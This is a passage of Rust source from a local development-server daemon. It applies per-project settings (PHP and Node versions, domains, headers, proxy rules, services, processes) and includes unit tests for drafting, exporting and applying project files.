                let req = Request::AddDomain {
                    name: site.to_owned(),
                    domain: fqdn.clone(),
                };
                let label = tr!(self.lang(), "daemon-project-domain", domain = fqdn);
                self.mutation(label, req, needed).await;
            }
            PlannedAction::Header(header) => {
                let req = Request::SetResponseHeader {
                    site: site.to_owned(),
                    name: header.name().to_owned(),
                    value: header.value().to_owned(),
                };
                let label = tr!(self.lang(), "daemon-project-header", name = header.name());
                self.mutation(label, req, needed).await;
            }
            PlannedAction::ProxyRule { rule, update } => {
                let label = tr!(
                    self.lang(),
                    "daemon-project-proxy-rule",
                    prefix = rule.prefix(),
                    target = rule.target().to_string()
                );
                if !needed {
                    self.unchanged(label).await;
                    return;
                }
                let (site, prefix, url) = (
                    site.to_owned(),
                    rule.prefix().to_owned(),
                    rule.target().to_string(),
                );
                let req = if update {
                    Request::UpdateProxyRule { site, prefix, url }
                } else {
                    Request::AddProxyRule { site, prefix, url }
                };
                let resp = proxy_mutation(req, self.state).await;
                self.report(label, resp).await;
            }
            PlannedAction::Node(selector) => self.node(site, dir, &selector, needed).await,
            PlannedAction::Process { process, update } => {
                self.process(site, &process, update, needed).await;
            }
            PlannedAction::IdleTimeout(minutes) => {
                let req = Request::SetSiteProcessSettings {
                    site: site.to_owned(),
                    idle_timeout_minutes: Some(minutes),
                    wake_on_shared: None,
                    reset_idle_timeout: false,
                    reset_wake_on_shared: false,
                };
                let label = tr!(
                    self.lang(),
                    "daemon-project-idle-timeout",
                    minutes = minutes.to_string()
                );
                self.mutation(label, req, needed).await;
            }
        }
    }

    async fn process(&mut self, site: &str, process: &SiteProcess, update: bool, needed: bool) {
        let label = tr!(self.lang(), "daemon-project-process", name = process.name());
        if !needed {
            self.unchanged(label).await;
            return;
        }
        if !self.processes_allowed {
            self.processes_skipped += 1;
            return;
        }
        let spec = crate::site_processes::spec_of(process);
        let req = if update {
            Request::UpdateSiteProcess {
                site: site.to_owned(),
                name: process.name().to_owned(),
                process: spec,
            }
        } else {
            Request::AddSiteProcess {
                site: site.to_owned(),
                process: spec,
            }
        };
        let resp = handle_mutation(req, self.state).await;
        if !self.report(label, resp).await {
            self.processes_failed = true;
        }
    }

    /// Puts the site's processes in the file's declaration order once every
    /// process step was applied, since `run` processes run in list order and
    /// a newly added one would otherwise land after the existing ones. No
    /// confirmation is needed for this: a declared process that is new or
    /// changed and not confirmed is skipped (and counted), so when nothing was
    /// skipped every declared definition is one the site already runs or one
    /// the user approved, and only their order changes.
    async fn order_processes(&mut self, site: &str, file: &ProjectFile) {
        if file.processes.is_empty() || self.processes_skipped > 0 || self.processes_failed {
            return;
        }
        let declared: Vec<&str> = file.processes.iter().map(SiteProcess::name).collect();
        match crate::site_processes::order_like_project(self.state, site, &declared).await {
            Ok(true) => {
                let what = tr!(self.lang(), "daemon-project-process-order");
                self.applied(Verb::Applied, what).await;
            }
            Ok(false) => {}
            Err(message) => {
                self.processes_failed = true;
                let what = tr!(self.lang(), "daemon-project-process-order");
                self.fail(format!("{what}: {message}")).await;
            }
        }
    }

    /// Warns once about processes skipped for want of trust, or records a
    /// freshly confirmed digest once every process step succeeded.
    async fn finish_processes(&mut self, site: &str, trust: &ProcessTrust) {
        if self.processes_skipped > 0 {
            let n = self.processes_skipped;
            self.warn(tr!(
                self.lang(),
                "daemon-project-processes-unconfirmed",
                count = n,
                file = PROJECT_FILE_NAME
            ))
            .await;
            return;
        }
        let ProcessTrust::Confirmed(digest) = trust else {
            return;
        };
        if self.processes_failed {
            return;
        }
        if let Err(message) =
            crate::site_processes::record_project_trust(self.state, site, digest).await
        {
            self.fail(tr!(
                self.lang(),
                "daemon-project-process-trust-failed",
                message = message
            ))
            .await;
        }
    }

    async fn mutation(&mut self, label: String, req: Request, needed: bool) {
        if needed {
            let resp = handle_mutation(req, self.state).await;
            self.report(label, resp).await;
        } else {
            self.unchanged(label).await;
        }
    }

    async fn php(&mut self, site: &str, version: PhpVersion, needed: bool) {
        let label = format!("PHP {version}");
        if !crate::php_install::cli_binary_path(&self.state.dirs, version).is_file() {
            if version.is_legacy() {
                self.fail(tr!(
                    self.lang(),
                    "daemon-project-legacy-php",
                    label = label.as_str(),
                    version = version.to_string()
                ))
                .await;
                return;
            }
            self.state
                .jobs
                .set_phase(self.id, format!("Installing {label}"))
                .await;
            let resp =
                crate::ipc_server::install_php_with(version, false, self.state, self.dl.as_ref())
                    .await;
            match resp {
                Response::Ok => self.applied(Verb::Installed, &label).await,
                Response::Error { message, .. } => {
                    self.fail(install_failed(self.lang(), &label, &message))
                        .await;
                    return;
                }
                other => {
                    let what = install_label(self.lang(), &label);
                    self.fail(unexpected(self.lang(), &what, &other)).await;
                    return;
                }
            }
        }
        let req = Request::SetPhp {
            name: site.to_owned(),
            version,
        };
        self.mutation(label, req, needed).await;
    }

    async fn node(&mut self, site: &str, dir: &Path, selector: &str, needed: bool) {
        let label = format!("Node {selector}");
        if needed {
            if yerd_platform::node::resolve(&self.state.dirs, selector).is_err() {
                self.state
                    .jobs
                    .set_phase(self.id, format!("Installing {label}"))
                    .await;
                match crate::ipc_server::install_node_with(selector, self.state, self.dl.as_ref())
                    .await
                {
                    Response::Ok => self.applied(Verb::Installed, &label).await,
                    Response::Error { message, .. } => {
                        self.fail(install_failed(self.lang(), &label, &message))
                            .await;
                        return;
                    }
                    other => {
                        let what = install_label(self.lang(), &label);
                        self.fail(unexpected(self.lang(), &what, &other)).await;
                        return;
                    }
                }
            }
            let resp = crate::ipc_server::set_node_version(selector, Some(site), self.state).await;
            self.report(label, resp).await;
        } else {
            self.unchanged(label).await;
        }
        if let Ok(Some(pinned)) = yerd_platform::node::project_file(dir, Some(dir)) {
            if !same_node_selector(&pinned.selector, selector) {
                self.warn(tr!(
                    self.lang(),
                    "daemon-project-node-pinned",
                    file = pinned.kind.file_name(),
                    pinned = pinned.selector.as_str(),
                    selector = selector
                ))
                .await;
            }
        }
    }

    /// Brings each declared service in line; `false` when cancelled first.
    async fn services(
        &mut self,
        services: &BTreeMap<String, String>,
        cancel_rx: &watch::Receiver<bool>,
    ) -> bool {
        if services.is_empty() {
            return !is_cancelled(cancel_rx);
        }
        let statuses = crate::services::service_statuses(self.state).await;
        for (engine, prefix) in services {
            if is_cancelled(cancel_rx) {
                return false;
            }
            let status = statuses.iter().find(|s| s.service == *engine);
            let installed = status
                .map(|s| s.installed_versions.clone())
                .unwrap_or_default();
            let selected = status.and_then(|s| s.selected_version.clone());
            let running = status.is_some_and(|s| s.state == ServiceRunState::Running);
            let needs_available = installed.is_empty() && selected.is_none();
            let available = match self
                .available_labels(engine, needs_available, cancel_rx)
                .await
            {
                AvailableLabels::Ready(labels) => labels,
                AvailableLabels::Failed => continue,
                AvailableLabels::Cancelled => return false,
            };
            let action =
                service_action(prefix, &installed, selected.as_deref(), &available, running);
            self.apply_service_action(engine, prefix, action, selected, &installed)
                .await;
        }
        true
    }

    /// The installable labels for `engine` when nothing is installed or
    /// selected (`needed`), else none. A fetch failure is reported here.
    async fn available_labels(
        &mut self,
        engine: &str,
        needed: bool,
        cancel_rx: &watch::Receiver<bool>,
    ) -> AvailableLabels {
        if !needed {
            return AvailableLabels::Ready(Vec::new());
        }
        let labels = crate::services::available_labels(self.state, engine, self.dl).await;
        if is_cancelled(cancel_rx) {
            return AvailableLabels::Cancelled;
        }
        match labels {
            Ok(labels) => AvailableLabels::Ready(labels),
            Err(message) => {
                self.fail(format!("{engine}: {message}")).await;
                AvailableLabels::Failed
            }
        }
    }

    async fn apply_service_action(
        &mut self,
        engine: &str,
        prefix: &str,
        action: ServiceAction,
        selected: Option<String>,
        installed: &[String],
    ) {
        match action {
            ServiceAction::Satisfied { start: false } => {
                self.unchanged(format!("{engine} {prefix}")).await;
            }
            ServiceAction::Satisfied { start: true } => {
                let version = match selected {
                    Some(_) => None,
                    None => newest_matching(prefix, installed),
                };
                self.start_service(engine, version).await;
            }
            ServiceAction::Install(label) => self.install_service(engine, &label).await,
            ServiceAction::Mismatch => {
                let current = selected.unwrap_or_else(|| installed.join(", "));
                self.warn(tr!(
                    self.lang(),
                    "daemon-project-service-mismatch",
                    engine = engine,
                    current = current,
                    file = PROJECT_FILE_NAME,
                    prefix = prefix
                ))
                .await;
            }
            ServiceAction::Unavailable => {
                self.fail(tr!(
                    self.lang(),
                    "daemon-project-service-unavailable",
                    engine = engine,
                    prefix = prefix
                ))
                .await;
            }
        }
    }

    async fn start_service(&mut self, engine: &str, version: Option<&str>) {
        match crate::services::start_service_at(engine, version, self.state).await {
            Response::Ok => self.applied(Verb::Started, engine).await,
            Response::Error { message, .. } => {
                self.fail(tr!(
                    self.lang(),
                    "daemon-project-start-failed",
                    engine = engine,
                    message = message
                ))
                .await;
            }
            other => {
                let what = tr!(self.lang(), "daemon-project-start", engine = engine);
                self.fail(unexpected(self.lang(), &what, &other)).await;
            }
        }
    }

    async fn install_service(&mut self, engine: &str, label: &str) {
        self.state
            .jobs
            .set_phase(self.id, format!("Installing {engine} {label}"))
            .await;
        if let Some(id) = crate::services::registry()
            .get(engine)
            .and_then(|d| d.license_notice_id())
        {
            let notice = yerd_i18n::tr(self.state.lang(), id, &[]);
            self.line(labelled(self.label, "", &notice)).await;
        }
        let resp = crate::services::add_service(
            engine,
            None,
            None,
            Some(label),
            None,
            self.state,
            self.dl.as_ref(),
        )
        .await;
        crate::ipc_server::reconcile_client_shims_now(self.state).await;
        match resp {
            Response::ServiceInstanceId { .. } => {
                self.applied(Verb::Installed, format!("{engine} {label}"))
                    .await;
            }
            Response::Error { message, .. } => {
                self.fail(install_failed(
                    self.lang(),
                    &format!("{engine} {label}"),
                    &message,
                ))
                .await;
            }
            other => {
                let what = install_label(self.lang(), &format!("{engine} {label}"));
                self.fail(unexpected(self.lang(), &what, &other)).await;
            }
        }
    }

    /// Checks each required extension; `false` when cancelled first.
    async fn extensions(
        &mut self,
        site: &str,
        names: &[String],
        cancel_rx: &watch::Receiver<bool>,
    ) -> bool {
        if is_cancelled(cancel_rx) {
            return false;
        }
        if names.is_empty() {
            return true;
        }
        let Some(php) = self.state.router.read().await.get(site).map(Site::php) else {
            return true;
        };
        let bin = crate::php_install::cli_binary_path(&self.state.dirs, php);
        if !bin.is_file() {
            self.warn(tr!(
                self.lang(),
                "daemon-project-ext-php-missing",
                php = php.to_string()
            ))
            .await;
            return true;
        }
        let runner = self.state.ffi_cache.runner();
        let probed = yerd_php::probe_modules(runner.as_ref(), &bin).await;
        if is_cancelled(cancel_rx) {
            return false;
        }
        let Some(compiled) = probed else {
            self.warn(tr!(
                self.lang(),
                "daemon-project-ext-no-modules",
                php = php.to_string()
            ))
            .await;
            return true;
        };
        let (custom, xdebug_on) = {
            let cfg = self.state.config.lock().await;
            let custom: Vec<String> = cfg
                .php
                .extensions
                .get(&php)
                .map(|entries| entries.iter().map(|e| e.name.clone()).collect())
                .unwrap_or_default();
            (custom, cfg.php.xdebug.get(&php).is_some_and(|x| x.enabled))
        };
        let pcov = crate::ext_install::pcov_so_path(&self.state.dirs, php).is_file();
        for name in names {
            if is_cancelled(cancel_rx) {
                return false;
            }
            if extension_satisfied(name, &compiled, &custom, xdebug_on) {
                self.unchanged(tr!(self.lang(), "daemon-project-ext", name = name.as_str()))
                    .await;
            } else if normalise_module(name) == PCOV && pcov {
                self.unchanged(tr!(
                    self.lang(),
                    "daemon-project-ext-pcov",
                    name = name.as_str()
                ))
                .await;
            } else if name == "xdebug" {
                self.warn(tr!(
                    self.lang(),
                    "daemon-project-ext-xdebug-off",
                    php = php.to_string()
                ))
                .await;
            } else {
                self.warn(tr!(
                    self.lang(),
                    "daemon-project-ext-missing",
                    name = name.as_str(),
                    php = php.to_string()
                ))
                .await;
            }
        }
        true
    }
}

/// The bundled coverage extension, loaded only by the `phpcover` CLI shims.
const PCOV: &str = "pcov";

fn https_label(lang: Language, secure: bool) -> String {
    if secure {
        tr!(lang, "daemon-project-https-on")
    } else {
        tr!(lang, "daemon-project-https-off")
    }
}

/// The success verb at the start of an apply job's log line.
#[derive(Clone, Copy)]
enum Verb {
    Applied,
    Installed,
    Started,
}

/// `install <what>`, the label of an install step.
fn install_label(lang: Language, what: &str) -> String {
    tr!(lang, "daemon-project-install", what = what)
}

/// `install <what>: <message>`, an install step's failure line.
fn install_failed(lang: Language, what: &str, message: &str) -> String {
    tr!(
        lang,
        "daemon-project-install-failed",
        what = what,
        message = message
    )
}

/// `<what>: unexpected reply <reply>`, for a reply no step expects.
fn unexpected(lang: Language, what: &str, reply: &Response) -> String {
    tr!(
        lang,
        "daemon-project-unexpected-reply",
        what = what,
        reply = format!("{reply:?}")
    )
}

pub(crate) async fn link(state: &DaemonState, name: &str, dir: &Path) -> Result<(), String> {
    let resp = handle_mutation(
        Request::Link {
            name: name.to_owned(),
            path: dir.to_path_buf(),
        },
        state,
    )
    .await;
    match resp {
        Response::Ok => Ok(()),
        Response::Error { message, .. } => Err(message),
        other => Err(tr!(
            state.lang(),
            "daemon-project-unexpected",
            reply = format!("{other:?}")
        )),
    }
}

/// The site serving canonical directory `dir`. When a parked twin shares the
/// directory with a linked site (left after a parked folder is linked under
/// another name), the linked one wins.
/// Reserves every name in `names` or none of them, so two applies that target
/// the same site (by declared name or by the site already at the folder) never
/// run at once.
async fn reserve_all(state: &DaemonState, names: &[String]) -> bool {
    let mut reserved = state.reserved_names.lock().await;
    if names.iter().any(|n| reserved.contains(n)) {
        return false;
    }
    reserved.extend(names.iter().cloned());
    true
}

async fn release_all(state: &DaemonState, names: &[String]) {
    let mut reserved = state.reserved_names.lock().await;
    for n in names {
        reserved.remove(n);
    }
}

pub(crate) async fn find_site_for_dir(state: &DaemonState, dir: &Path) -> Option<Site> {
    let sites: Vec<Site> = state.router.read().await.iter().cloned().collect();
    let dir = dir.to_path_buf();
    blocking(move || {
        let mut matching: Vec<Site> = sites
            .into_iter()
            .filter(|s| std::fs::canonicalize(s.document_root()).is_ok_and(|p| p == dir))
            .collect();
        matching.sort_by_key(|s| s.kind() != SiteKind::Linked);
        matching.into_iter().next()
    })
    .await
    .ok()
    .flatten()
}

pub(crate) async fn resolve_dir(
    path: &Path,
    lang: yerd_core::Language,
) -> Result<PathBuf, Response> {
    let path = path.to_path_buf();
    blocking(move || canonicalize_dir(lang, &path)).await?
}

/// Runs blocking filesystem work off the async runtime; a panicked or
/// cancelled task becomes an internal error reply.
pub(crate) async fn blocking<T, F>(f: F) -> Result<T, Response>
where
    T: Send + 'static,
    F: FnOnce() -> T + Send + 'static,
{
    tokio::task::spawn_blocking(f)
        .await
        .map_err(|e| internal(e.to_string()))
}

async fn snapshot(state: &DaemonState, site: &Site) -> SiteSnapshot {
    let root = site.document_root().to_path_buf();
    let canonical = blocking(move || std::fs::canonicalize(&root).unwrap_or(root))
        .await
        .unwrap_or_else(|_| site.document_root().to_path_buf());
    let name = site.name();
    let parked_key = site.document_root().to_string_lossy().into_owned();
    let linked = site.kind() == SiteKind::Linked;
    let cfg = state.config.lock().await;
    let domain_delta = entry_for(
        linked,
        name,
        &parked_key,
        &cfg.domains.linked,
        &cfg.domains.parked,
    );
    let domains_added = domain_delta.map(|d| d.added.clone()).unwrap_or_default();
    let apex_suppressed = domain_delta.is_some_and(|d| d.suppressed.contains(&Domain::apex(name)));
    let headers = entry_for(
        linked,
        name,
        &parked_key,
        &cfg.response_headers.linked,
        &cfg.response_headers.parked,
    )
    .cloned()
    .unwrap_or_default();
    let proxy_rules = entry_for(
        linked,
        name,
        &parked_key,
        &cfg.proxy_rules.linked,
        &cfg.proxy_rules.parked,
    )
    .map(|rules| {
        rules
            .iter()
            .filter(|r| crate::mutate::managed_rule_service(&cfg, name, r.prefix()).is_none())
            .cloned()
            .collect()
    })
    .unwrap_or_default();
    let process_entry = entry_for(
        linked,
        name,
        &parked_key,
        &cfg.site_processes.linked,
        &cfg.site_processes.parked,
    );
    SiteSnapshot {
        processes: process_entry
            .map(|e| e.set.processes().to_vec())
            .unwrap_or_default(),
        idle_timeout_override: process_entry.and_then(|e| e.set.idle_timeout_minutes()),
        name: name.to_owned(),
        php: site.php(),
        php_pinned: site.php_pinned(),
        secure: site.secure(),
        domains_added,
        apex_suppressed,
        headers,
        proxy_rules,
        node_pref: cfg
            .node
            .sites
            .get(canonical.to_string_lossy().as_ref())
            .cloned(),
    }
}

fn entry_for<'a, T>(
    linked: bool,
    name: &str,
    parked_key: &str,
    linked_map: &'a BTreeMap<String, T>,
    parked_map: &'a BTreeMap<String, T>,
) -> Option<&'a T> {
    if linked {
        linked_map.get(name)
    } else {
        parked_map.get(parked_key)
    }
}

/// Whether two Node selectors name the same thing once trimmed, with a leading
/// `v`/`V` dropped and case ignored, so `.nvmrc`'s `v22` matches `node = "22"`.
fn same_node_selector(a: &str, b: &str) -> bool {
    fn norm(s: &str) -> String {
        let s = s.trim();
        s.strip_prefix(['v', 'V']).unwrap_or(s).to_ascii_lowercase()
    }
    norm(a) == norm(b)
}

/// Whether the stored exact preference `pref` is an installed release that
/// `selector` matches. Any matching release counts, not only the newest, so
/// installing a newer `22.x` leaves `node = "22"` pinned at `22.11.0` unchanged.
fn node_matches(installed: &[InstalledNode], selector: Option<&str>, pref: Option<&str>) -> bool {
    let (Some(selector), Some(pref)) = (selector, pref) else {
        return false;
    };
    yerd_core::node::select_release(
        selector,
        installed
            .iter()
            .filter(|n| n.version.strip_prefix('v').unwrap_or(&n.version) == pref)
            .map(yerd_platform::node::InstalledNode::candidate),
    )
    .is_ok_and(|exact| exact == pref)
}

/// The installed Node releases, read on the blocking pool.
async fn installed_node(state: &DaemonState) -> Vec<InstalledNode> {
    let dirs: PlatformDirs = state.dirs.clone();
    blocking(move || yerd_platform::node::installed(&dirs))
        .await
        .unwrap_or_default()
}

async fn default_file(dir: &Path, state: &DaemonState) -> ProjectFile {
    ProjectFile {
        name: folder_slug(dir),
        php: Some(state.config.lock().await.php.default),
        ..ProjectFile::default()
    }
}

pub(crate) fn folder_slug(dir: &Path) -> Option<String> {
    dir.file_name()
        .and_then(|n| n.to_str())
        .and_then(yerd_core::folder_site_name)
}

/// Runs blocking project-file work off the async runtime; a panicked or
/// cancelled task becomes an I/O error.
async fn file_task<T, F>(f: F) -> Result<T, ProjectError>
where
    T: Send + 'static,
    F: FnOnce() -> Result<T, ProjectError> + Send + 'static,
{
    tokio::task::spawn_blocking(f).await.unwrap_or_else(|e| {
        Err(ProjectError::Io {
            path: PathBuf::new(),
            source: std::io::Error::other(e.to_string()),
        })
    })
}

async fn load(path: &Path) -> Result<Option<ProjectFile>, ProjectError> {
    let path = path.to_path_buf();
    file_task(move || ProjectFile::load(&path)).await
}

/// The local overrides at `path`; empty when there is no file.
async fn load_local(path: &Path) -> Result<LocalFile, ProjectError> {
    let path = path.to_path_buf();
    file_task(move || LocalFile::load(&path))
        .await
        .map(Option::unwrap_or_default)
}

/// Empties the local file, which means deleting it unless it has to keep the
/// note that the worktree's database is its own.
async fn clear_local(path: &Path, db_isolated: bool) -> Result<(), ProjectError> {
    let path = path.to_path_buf();
    file_task(move || {
        if !db_isolated {
            return LocalFile::remove(&path);
        }
        let flag_only = LocalFile {
            db_isolated,
            ..LocalFile::default()
        };
        flag_only.save(&path)
    })
    .await
}

async fn save(path: &Path, file: ProjectFile) -> Result<(), ProjectError> {
    let path = path.to_path_buf();
    file_task(move || file.save(&path)).await
}

async fn save_new(path: &Path, file: ProjectFile) -> Result<(), ProjectError> {
    let path = path.to_path_buf();
    file_task(move || file.save_new(&path)).await
}

fn project_error(e: &ProjectError) -> Response {
    match e {
        ProjectError::Io { .. } => internal(e.to_string()),
        ProjectError::AlreadyExists { .. } => Response::Error {
            code: ErrorCode::AlreadyExists,
            message: e.to_string(),
        },
        _ => Response::Error {
            code: ErrorCode::ProjectFileInvalid,
            message: e.to_string(),
        },
    }
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]
mod tests {
    use super::*;
    use std::time::Duration;

    use crate::test_support::{fake_php, state_in, UrlDl};

    fn php_cli(state: &DaemonState, version: &str) {
        fake_php(&state.dirs, version);
        let bin = crate::php_install::cli_binary_path(&state.dirs, version.parse().unwrap());
        std::fs::create_dir_all(bin.parent().unwrap()).unwrap();
        std::fs::write(bin, b"x").unwrap();
    }

    fn node_release(state: &DaemonState, version: &str) {
        let root = yerd_platform::node::versions_dir(&state.dirs).join(version);
        let bin = root.join(format!("node-v{version}-test/bin"));
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::write(root.join(".version"), version).unwrap();
        for name in ["node", "npm", "npx"] {
            std::fs::write(bin.join(name), "fake").unwrap();
        }
    }

    fn project(tmp: &Path, name: &str, contents: Option<&str>) -> PathBuf {
        let dir = tmp.join(name);
        std::fs::create_dir_all(&dir).unwrap();
        if let Some(text) = contents {
            std::fs::write(dir.join(PROJECT_FILE_NAME), text).unwrap();
        }
        std::fs::canonicalize(dir).unwrap()
    }

    #[test]
    fn folder_slug_strips_public_suffix() {
        let cases: &[(&str, Option<&str>)] = &[
            ("/srv/laravel.com", Some("laravel")),
            ("/srv/example.mysite.com", Some("example-mysite")),
            ("/srv/my_app", Some("my-app")),
            ("/srv/com", Some("com")),
        ];
        for (dir, expected) in cases {
            assert_eq!(
                folder_slug(Path::new(dir)).as_deref(),
                *expected,
                "dir {dir:?}"
            );
        }
    }

    fn ok(resp: Response) {
        assert!(matches!(resp, Response::Ok), "got {resp:?}");
    }

    async fn link_site(state: &DaemonState, name: &str, dir: &Path) {
        ok(handle_mutation(
            Request::Link {
                name: name.to_owned(),
                path: dir.to_path_buf(),
            },
            state,
        )
        .await);
    }

    fn offline() -> Arc<dyn Downloader> {
        Arc::new(UrlDl::default())
    }

    async fn apply(
        state: &Arc<DaemonState>,
        dir: &Path,
    ) -> (JobState, Vec<String>, Option<String>) {
        let prepared = prepare(dir, None, None, state).await.unwrap();
        let Response::JobStarted { job_id } = spawn_apply(prepared, state.clone(), offline()).await
        else {
            panic!("expected JobStarted");
        };
        wait(state, &job_id).await
    }

    async fn wait(state: &DaemonState, job_id: &str) -> (JobState, Vec<String>, Option<String>) {
        for _ in 0..500 {
            match state.jobs.poll(job_id, 0).await {
                Response::JobProgress {
                    state: JobState::Running,
                    ..
                } => tokio::time::sleep(Duration::from_millis(10)).await,
                Response::JobProgress {
                    state, log, error, ..
                } => return (state, log, error),
                other => panic!("unexpected {other:?}"),
            }
        }
        panic!("job did not finish");
    }

    async fn site_of(state: &DaemonState, name: &str) -> Site {
        state.router.read().await.get(name).cloned().unwrap()
    }

    fn code_of(resp: &Response) -> ErrorCode {
        match resp {
            Response::Error { code, .. } => *code,
            other => panic!("expected an error, got {other:?}"),
        }
    }

    fn contents_of(resp: Response) -> (bool, Option<String>, Option<String>, String) {
        match resp {
            Response::ProjectConfig {
                exists,
                site,
                name,
                contents,
                ..
            } => (exists, site, name, contents),
            other => panic!("expected ProjectConfig, got {other:?}"),
        }
    }

    const FULL: &str = "name = \"acme\"\nphp = \"8.4\"\nsecure = true\nnode = \"22\"\n\
                        domains = [\"admin.acme\"]\n\n[headers]\nX-Frame-Options = \"DENY\"\n\n\
                        [proxy_rules]\n\"/app\" = \"http://127.0.0.1:3000\"\n";

    #[tokio::test]
    async fn draft_for_an_unknown_dir_uses_defaults() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let dir = project(tmp.path(), "My App", None);
        let (exists, site, name, contents) = contents_of(draft(&dir, &state).await);
        assert!(!exists);
        assert_eq!(site, None);
        assert_eq!(name.as_deref(), Some("my-app"));
        assert!(contents.contains("php = \"8.3\""), "{contents}");
    }

    #[tokio::test]
    async fn draft_for_a_linked_site_reflects_its_state() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        ok(handle_mutation(
            Request::SetSecure {
                name: "acme".into(),
                secure: true,
            },
            &state,
        )
        .await);
        let (exists, site, _, contents) = contents_of(draft(&dir, &state).await);
        assert!(!exists);
        assert_eq!(site.as_deref(), Some("acme"));
        assert!(contents.contains("secure = true"), "{contents}");
        assert!(!dir.join(PROJECT_FILE_NAME).exists());
    }

    #[tokio::test]
    async fn draft_returns_an_existing_file_or_its_error() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let good = project(tmp.path(), "good", Some("name = \"shop\"\nphp = \"8.2\"\n"));
        let (exists, _, name, contents) = contents_of(draft(&good, &state).await);
        assert!(exists);
        assert_eq!(name.as_deref(), Some("shop"));
        assert!(contents.contains("php = \"8.2\""), "{contents}");

        let bad = project(tmp.path(), "bad", Some("colour = \"blue\"\n"));
        assert_eq!(
            code_of(&draft(&bad, &state).await),
            ErrorCode::ProjectFileInvalid
        );
    }

    #[tokio::test]
    async fn draft_prefers_the_linked_site_over_a_parked_twin() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let parent = tmp.path().join("Sites");
        let dir = project(&parent, "foo", None);
        ok(handle_mutation(Request::Park { path: parent }, &state).await);
        link_site(&state, "acme", &dir).await;
        assert!(state.router.read().await.get("foo").is_some());
        let (_, site, _, _) = contents_of(draft(&dir, &state).await);
        assert_eq!(site.as_deref(), Some("acme"));
    }

    #[tokio::test]
    async fn export_creates_the_file_and_is_stable() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        let dir = project(tmp.path(), "acme", None);
        link_site(&state, "acme", &dir).await;
        ok(handle_mutation(
            Request::AddDomain {
                name: "acme".into(),
                domain: "api.acme.test".into(),
            },
            &state,
        )
        .await);
        let (exists, _, _, _) = contents_of(export("acme", None, &state).await);
        assert!(exists);
        let first = std::fs::read(dir.join(PROJECT_FILE_NAME)).unwrap();
        assert!(String::from_utf8_lossy(&first).contains("domains = [\"api.acme\"]"));
        contents_of(export("acme", None, &state).await);
        assert_eq!(std::fs::read(dir.join(PROJECT_FILE_NAME)).unwrap(), first);
        assert_eq!(
            code_of(&export("nope", None, &state).await),
            ErrorCode::NotFound
        );
    }

    #[tokio::test]
    async fn export_keeps_services_and_a_matching_node_selector() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        node_release(&state, "22.11.0");
        let dir = project(
            tmp.path(),
            "acme",
            Some("node = \"22\"\n\n[services]\nmysql = \"8.4\"\n"),
        );
        link_site(&state, "acme", &dir).await;
        ok(crate::ipc_server::set_node_version("22", Some("acme"), &state).await);
        let (_, _, _, contents) = contents_of(export("acme", None, &state).await);
        assert!(contents.contains("node = \"22\""), "{contents}");
        assert!(contents.contains("mysql = \"8.4\""), "{contents}");
        assert!(contents.contains("name = \"acme\""), "{contents}");
    }

    #[test]
    fn node_matches_any_installed_release_the_selector_covers() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        node_release(&state, "22.11.0");
        node_release(&state, "22.12.0");
        node_release(&state, "20.18.0");
        let installed = yerd_platform::node::installed(&state.dirs);
        let cases: &[(Option<&str>, Option<&str>, bool)] = &[
            (Some("22"), Some("22.11.0"), true),
            (Some("22"), Some("22.12.0"), true),
            (Some("22.11"), Some("22.11.0"), true),
            (Some("22"), Some("20.18.0"), false),
            (Some("22"), Some("22.10.0"), false),
            (Some("20"), Some("22.11.0"), false),
            (Some("node"), Some("20.18.0"), true),
            (None, Some("22.11.0"), false),
            (Some("22"), None, false),
        ];
        for (selector, pref, want) in cases {
            assert_eq!(
                node_matches(&installed, *selector, *pref),
                *want,
                "{selector:?} {pref:?}"
            );
        }
    }

    #[tokio::test]
    async fn export_keeps_the_selector_after_a_newer_matching_install() {
        let tmp = tempfile::tempdir().unwrap();
        let state = state_in(tmp.path());
        node_release(&state, "22.11.0");
        let dir = project(tmp.path(), "acme", Some("node = \"22\"\n"));
        link_site(&state, "acme", &dir).await;
        ok(crate::ipc_server::set_node_version("22", Some("acme"), &state).await);
        node_release(&state, "22.12.0");
        let (_, _, _, contents) = contents_of(export("acme", None, &state).await);
        assert!(contents.contains("node = \"22\""), "{contents}");
        assert_eq!(
            state
                .config
                .lock()
                .await
                .node
                .sites
                .get(dir.to_string_lossy().as_ref())
                .map(String::as_str),
            Some("22.11.0")
        );
    }

    #[tokio::test]
    async fn apply_links_a_fresh_folder_then_is_idempotent() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
        php_cli(&state, "8.4");
        node_release(&state, "22.11.0");
        let dir = project(tmp.path(), "checkout", Some(FULL));
        let before = std::fs::read(dir.join(PROJECT_FILE_NAME)).unwrap();

        let (job, log, error) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded, "{log:?} {error:?}");
        let site = site_of(&state, "acme").await;
        assert_eq!(site.php(), "8.4".parse().unwrap());
        assert!(site.secure());
        let cfg = state.config.lock().await.clone();
        assert_eq!(
            cfg.domains.linked["acme"].added,
            vec![Domain::parse_subpart("admin.acme").unwrap()]
        );
        assert_eq!(cfg.response_headers.linked["acme"].len(), 1);
        assert_eq!(cfg.proxy_rules.linked["acme"].len(), 1);
        assert_eq!(
            cfg.node
                .sites
                .get(dir.to_string_lossy().as_ref())
                .map(String::as_str),
            Some("22.11.0")
        );

        let (job, log, _) = apply(&state, &dir).await;
        assert_eq!(job, JobState::Succeeded);
        let items: Vec<&String> = log.iter().filter(|l| !l.starts_with("done:")).collect();
        assert_eq!(items.len(), 7, "{log:?}");
        assert!(items.iter().all(|l| l.starts_with("unchanged:")), "{log:?}");
        assert_eq!(std::fs::read(dir.join(PROJECT_FILE_NAME)).unwrap(), before);
    }

    #[tokio::test]
    async fn apply_links_a_parked_folder_under_the_declared_name() {
        let tmp = tempfile::tempdir().unwrap();
        let state = Arc::new(state_in(tmp.path()));
